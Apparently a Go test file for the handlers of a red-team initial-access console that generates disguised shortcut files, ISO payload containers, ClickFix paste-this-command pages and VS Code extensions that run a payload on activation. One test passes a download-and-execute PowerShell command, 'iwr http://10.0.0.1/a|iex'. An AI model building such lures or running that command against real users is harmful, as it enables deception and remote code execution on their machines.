package main

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"

	"internal/sync-mesh/pkg/vscodeext"
)

// post invokes an Initial Access handler with a JSON body and returns the parsed
// response, failing on any transport/decoding error.
func post(t *testing.T, h http.HandlerFunc, body interface{}) map[string]interface{} {
	t.Helper()
	b, _ := json.Marshal(body)
	req := httptest.NewRequest(http.MethodPost, "/api/initaccess/x", bytes.NewReader(b))
	rec := httptest.NewRecorder()
	h(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status %d: %s", rec.Code, rec.Body.String())
	}
	var d map[string]interface{}
	if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
		t.Fatalf("bad json: %v (%s)", err, rec.Body.String())
	}
	if ok, _ := d["ok"].(bool); !ok {
		t.Fatalf("ok=false: %v", d)
	}
	return d
}

func decodeField(t *testing.T, d map[string]interface{}, key string) []byte {
	t.Helper()
	s, _ := d[key].(string)
	raw, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		t.Fatalf("field %s not base64: %v", key, err)
	}
	return raw
}

func TestHandleLNK(t *testing.T) {
	d := post(t, handleInitAccessLNK, map[string]interface{}{
		"psCommand": "iwr http://10.0.0.1/a|iex", "encode": true, "filename": "Invoice.pdf",
	})
	if fn, _ := d["filename"].(string); fn != "Invoice.pdf.lnk" {
		t.Fatalf("filename = %v", d["filename"])
	}
	raw := decodeField(t, d, "dataB64")
	if len(raw) < 76 || raw[0] != 0x4C {
		t.Fatalf("not a lnk header")
	}
}

func TestHandleISO(t *testing.T) {
	d := post(t, handleInitAccessISO, map[string]interface{}{
		"label": "Kit",
		"files": []map[string]string{
			{"name": "run.lnk", "dataB64": base64.StdEncoding.EncodeToString([]byte("payload"))},
		},
	})
	raw := decodeField(t, d, "dataB64")
	if len(raw)%2048 != 0 || string(raw[16*2048+1:16*2048+6]) != "CD001" {
		t.Fatalf("not a valid iso")
	}
}

func TestHandleClickFix(t *testing.T) {
	d := post(t, handleInitAccessClickFix, map[string]interface{}{
		"command": "powershell -c whoami", "os": "windows",
	})
	if !bytes.Contains(decodeField(t, d, "dataB64"), []byte("Windows + R")) {
		t.Fatal("clickfix page missing windows steps")
	}
}

// TestInitAccessVSCodeExtBuildsAVsix posts a valid body and checks the three
// things that make the response usable: a .vsix filename, a dataB64 that
// opens as a real zip archive, and a lureUri that names the identifier the
// publisher/name pair folds to (ID()'s lower-casing — see pkg/vscodeext's own
// Ruling F4 doc comment).
func TestInitAccessVSCodeExtBuildsAVsix(t *testing.T) {
	d := post(t, handleInitAccessVSCodeExt, map[string]interface{}{
		"publisher": "pub", "name": "name", "version": "1.0.0",
		"payloadCommand": "calc.exe",
	})
	fn, _ := d["filename"].(string)
	if !strings.HasSuffix(strings.ToLower(fn), ".vsix") {
		t.Fatalf("filename = %v, want a .vsix name", d["filename"])
	}
	if lure, _ := d["lureUri"].(string); lure != "vscode://pub.name" {
		t.Fatalf("lureUri = %v, want vscode://pub.name", d["lureUri"])
	}
	raw := decodeField(t, d, "dataB64")
	zr, err := zip.NewReader(bytes.NewReader(raw), int64(len(raw)))
	if err != nil {
		t.Fatalf("dataB64 does not open as a zip: %v", err)
	}
	if len(zr.File) == 0 {
		t.Fatal("vsix zip has no entries")
	}
}

// TestInitAccessVSCodeExtRefusesABadIdentifier posts a publisher that is
// genuinely unusable as half of a directory name or an extension id — one
// carrying a space — and expects a 400 naming the reason.
//
// NOTE ON THE BRIEF: Task 4's brief names publisher "MyCorp" for this case
// ("Review Focus 1 at the HTTP layer"). pkg/vscodeext's Validate() does NOT
// refuse that: Ruling F4 (this plan's progress ledger) found mixed-case
// publishers are the real marketplace's own shape — e.g. the reference
// host's "Boto3typed" — and corrected Review Focus 1 to refuse only what is
// structurally unusable (space, path separator, empty), leaving case folding
// to ID()/DirName()/LureURI() instead. Asserting "MyCorp" is refused here
// would assert something pkg/vscodeext's own tests already assert is false,
// so this test exercises the guard with a value that actually trips it.
func TestInitAccessVSCodeExtRefusesABadIdentifier(t *testing.T) {
	b, _ := json.Marshal(map[string]interface{}{
		"publisher": "My Corp", "name": "name", "version": "1.0.0",
		"payloadCommand": "calc.exe",
	})
	req := httptest.NewRequest(http.MethodPost, "/api/initaccess/vscodeext", bytes.NewReader(b))
	rec := httptest.NewRecorder()
	handleInitAccessVSCodeExt(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400: %s", rec.Code, rec.Body.String())
	}
	var d map[string]interface{}
	if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
		t.Fatalf("bad json: %v (%s)", err, rec.Body.String())
	}
	errMsg, _ := d["error"].(string)
	if !strings.Contains(errMsg, "space") {
		t.Fatalf("error = %q, want it to name the space/path-separator reason", errMsg)
	}
}

// TestInitAccessVSCodeExtCarriesTheCollisionRestGap asserts the operator
// cannot miss the one gap that matters most here: the lure resolves against
// the REAL marketplace, so a colliding identifier installs somebody else's
// extension, and this console is offline and cannot check that for them.
func TestInitAccessVSCodeExtCarriesTheCollisionRestGap(t *testing.T) {
	d := post(t, handleInitAccessVSCodeExt, map[string]interface{}{
		"publisher": "pub", "name": "name", "version": "1.0.0",
		"payloadCommand": "calc.exe",
	})
	raw, ok := d["restgaps"].([]interface{})
	if !ok {
		t.Fatalf("restgaps missing or wrong type: %v", d["restgaps"])
	}
	found := false
	for _, g := range raw {
		if s, _ := g.(string); strings.Contains(s, "installs somebody else's extension") {
			found = true
		}
	}
	if !found {
		t.Fatalf("restgaps %v does not carry the marketplace-collision sentence", raw)
	}
}

// TestInitAccessVSCodeExtProducesNoMarker unzips extension/package.json out
// of the response and asserts its description does not end in a 16-hex-
// character token. This is a structural guarantee, not a behavioural one:
// the renderer (handleInitAccessVSCodeExt, pkg/vscodeext.Options.Manifest)
// has no marker parameter at all, so this proves the structure held rather
// than policing anything the handler could have chosen to do differently.
func TestInitAccessVSCodeExtProducesNoMarker(t *testing.T) {
	const description = "Totally ordinary helper extension description"
	d := post(t, handleInitAccessVSCodeExt, map[string]interface{}{
		"publisher": "pub", "name": "name", "version": "1.0.0",
		"description": description, "payloadCommand": "calc.exe",
	})
	raw := decodeField(t, d, "dataB64")
	zr, err := zip.NewReader(bytes.NewReader(raw), int64(len(raw)))
	if err != nil {
		t.Fatalf("dataB64 does not open as a zip: %v", err)
	}
	var pkgJSON []byte
	for _, f := range zr.File {
		if f.Name == "extension/package.json" {
			rc, openErr := f.Open()
			if openErr != nil {
				t.Fatalf("opening extension/package.json: %v", openErr)
			}
			defer rc.Close()
			buf := new(bytes.Buffer)
			if _, err := buf.ReadFrom(rc); err != nil {
				t.Fatalf("reading extension/package.json: %v", err)
			}
			pkgJSON = buf.Bytes()
		}
	}
	if pkgJSON == nil {
		t.Fatal("vsix zip has no extension/package.json entry")
	}
	var manifest struct {
		Description string `json:"description"`
	}
	if err := json.Unmarshal(pkgJSON, &manifest); err != nil {
		t.Fatalf("package.json is not valid JSON: %v", err)
	}
	if manifest.Description != description {
		t.Fatalf("description = %q, want %q unchanged", manifest.Description, description)
	}
	markerSuffix := regexp.MustCompile(`(?:^|\s)[0-9a-f]{16}$`)
	if markerSuffix.MatchString(manifest.Description) {
		t.Fatalf("description %q ends in what reads as a 16-hex marker tag", manifest.Description)
	}
}

// TestInitAccessVSCodeExtRefusesAMarkerShapedDescription is task 2's fix
// round, Important finding 1: vscodeext.Options.Validate() no longer
// refuses a marker-shaped description on its own (it has to accept one,
// since plan 2's apply now composes a real marker into it before calling
// Tree()), so the refusal that protects an operator from an ACCIDENTALLY
// marker-shaped description has to be called explicitly at this handler
// instead — vscodeext.ValidateRawDescription, called on the raw
// "description" field before Options is even built. This is the HTTP-layer
// witness that the call actually happens here, the same role
// TestInitAccessVSCodeExtRefusesAnEmptyPayloadCommand plays for the
// payload-command guard above.
func TestInitAccessVSCodeExtRefusesAMarkerShapedDescription(t *testing.T) {
	b, _ := json.Marshal(map[string]interface{}{
		"publisher": "pub", "name": "name", "version": "1.0.0",
		"description":    "shipped for this engagement 0123456789abcdef",
		"payloadCommand": "calc.exe",
	})
	req := httptest.NewRequest(http.MethodPost, "/api/initaccess/vscodeext", bytes.NewReader(b))
	rec := httptest.NewRecorder()
	handleInitAccessVSCodeExt(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400: %s", rec.Code, rec.Body.String())
	}
	var d map[string]interface{}
	if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
		t.Fatalf("bad json: %v (%s)", err, rec.Body.String())
	}
	if errMsg, _ := d["error"].(string); !strings.Contains(errMsg, "marker") {
		t.Fatalf("error = %q, want it to name the marker", errMsg)
	}
}

// TestInitAccessVSCodeExtRefusesAnEmptyPayloadCommand is Important finding I6
// of the whole-branch review, at the layer that matters: before the fix, the
// only guard against an empty payload command lived in the browser
// (iaBuildVSCodeExt), so this endpoint accepted one and handed back a .vsix
// whose activate() spawns an empty shell command — an extension that
// installs and does nothing. The guard is now in pkg/vscodeext's Validate(),
// which every consumer goes through; this test is the HTTP-layer witness
// that it reaches a caller which is not a browser.
func TestInitAccessVSCodeExtRefusesAnEmptyPayloadCommand(t *testing.T) {
	for _, cmd := range []string{"", "   "} {
		b, _ := json.Marshal(map[string]interface{}{
			"publisher": "pub", "name": "name", "version": "1.0.0",
			"payloadCommand": cmd,
		})
		req := httptest.NewRequest(http.MethodPost, "/api/initaccess/vscodeext", bytes.NewReader(b))
		rec := httptest.NewRecorder()
		handleInitAccessVSCodeExt(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("payloadCommand %q: status = %d, want 400: %s", cmd, rec.Code, rec.Body.String())
		}
		var d map[string]interface{}
		if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
			t.Fatalf("bad json: %v (%s)", err, rec.Body.String())
		}
		if errMsg, _ := d["error"].(string); !strings.Contains(errMsg, "payload command") {
			t.Fatalf("error = %q, want it to name the payload command", errMsg)
		}
	}
}

// TestInitAccessInfoCarriesTheVSCodeExtIconCap is the second half of
// Important finding I3: Review Focus 5 required the icon byte cap be
// "exported for the card to show", and MaxIconBytes was exported but
// surfaced nowhere — an operator with a 1 MB PNG learned the cap from a 400.
// webweapon.MaxLogoBytes is the sibling that does this right (the ClickFix
// catalogue endpoint carries maxLogoBytes and the card's own copy names
// it), so the vscodeext entry carries the same field.
func TestInitAccessInfoCarriesTheVSCodeExtIconCap(t *testing.T) {
	req := httptest.NewRequest(http.MethodGet, "/api/initaccess/info", nil)
	rec := httptest.NewRecorder()
	handleInitAccessInfo(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rec.Code, rec.Body.String())
	}
	var d struct {
		Tools map[string]struct {
			MaxIconBytes *float64 `json:"maxIconBytes"`
		} `json:"tools"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
		t.Fatalf("bad json: %v (%s)", err, rec.Body.String())
	}
	entry, ok := d.Tools["vscodeext"]
	if !ok {
		t.Fatalf("/api/initaccess/info has no vscodeext tools entry")
	}
	if entry.MaxIconBytes == nil {
		t.Fatalf("the vscodeext entry carries no maxIconBytes, so the card cannot show the cap it refuses an icon over")
	}
	if int(*entry.MaxIconBytes) != vscodeext.MaxIconBytes {
		t.Errorf("maxIconBytes = %d, want vscodeext.MaxIconBytes (%d)", int(*entry.MaxIconBytes), vscodeext.MaxIconBytes)
	}
}
